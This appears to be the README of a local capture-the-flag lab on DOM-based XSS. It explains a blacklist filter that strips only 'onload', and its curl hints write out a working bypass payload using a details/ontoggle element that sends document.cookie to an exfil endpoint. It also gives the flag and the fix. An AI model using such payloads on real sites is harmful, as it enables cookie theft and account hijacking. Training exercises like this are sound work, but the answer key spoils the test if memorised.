# DOM-based XSS — Medium

**Category:** 03-xss
**Stack:** Node.js / Express (server) + vanilla JS (the bug, client-side) / jsdom (admin bot)
**Difficulty:** Medium — a naive client-side filter is now in place

## Objective

WelcomeHub's frontend now strips the substring `onload` (case-insensitive)
from the fragment before writing it into the page — entirely in
client-side JS, since that's where the whole bug lives. Get past it.

Flag: `FLAG{dom_xss_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11202
```

Visit: `http://localhost:11202`

## Tools to Use

- **Browser DevTools / view-source** — read the inline `<script>` on
  `/welcome` directly; this filter lives entirely in JS you can read
- **curl** — to submit the crafted URL for review

## Hints

1. Confirm `<svg onload=...>` is dead now — the `onload` text itself
   gets stripped before the HTML is ever parsed.
2. `onload` is one specific event name. Plenty of other elements fire
   their own events automatically on parse, with no interaction needed
   and no dependency on an image/resource load succeeding.
3. An initially-open `<details>` element fires `ontoggle` the instant
   it's parsed — and `ontoggle` isn't anywhere in this filter.

## Curl Hints

```bash
# Confirm this no longer works:
PAYLOAD1=$(python3 -c "import urllib.parse; print(urllib.parse.quote('<svg onload=fetch(1)>'))")
curl -s -X POST http://localhost:11202/report-to-admin \
  --data-urlencode "url=http://localhost:11202/welcome#$PAYLOAD1"

# Bypass with <details open ontoggle=...>:
PAYLOAD2=$(python3 -c "import urllib.parse; print(urllib.parse.quote('<details open ontoggle=fetch(\'/exfil?stolen=\'+document.cookie)>'))")
curl -s -X POST http://localhost:11202/report-to-admin \
  --data-urlencode "url=http://localhost:11202/welcome#$PAYLOAD2"

sleep 2
curl -s http://localhost:11202/check-solve
```

## What's Actually Happening (read after solving)

```js
function weakFilter(input) {
  return input.replace(/onload/gi, '');   // 🚨 one event name, case-insensitive, nothing else
}
```

Exactly the same root cause as every other "blacklist a known-bad
substring" bug in this suite — just living in the browser instead of
the server this time. There is no meaningfully complete blacklist of
"dangerous" HTML; the fix is encoding user data for the context you're
writing it into (here: use `textContent`, not `innerHTML`, since this
sink only ever needed to display plain text) rather than trying to
filter out bad input.
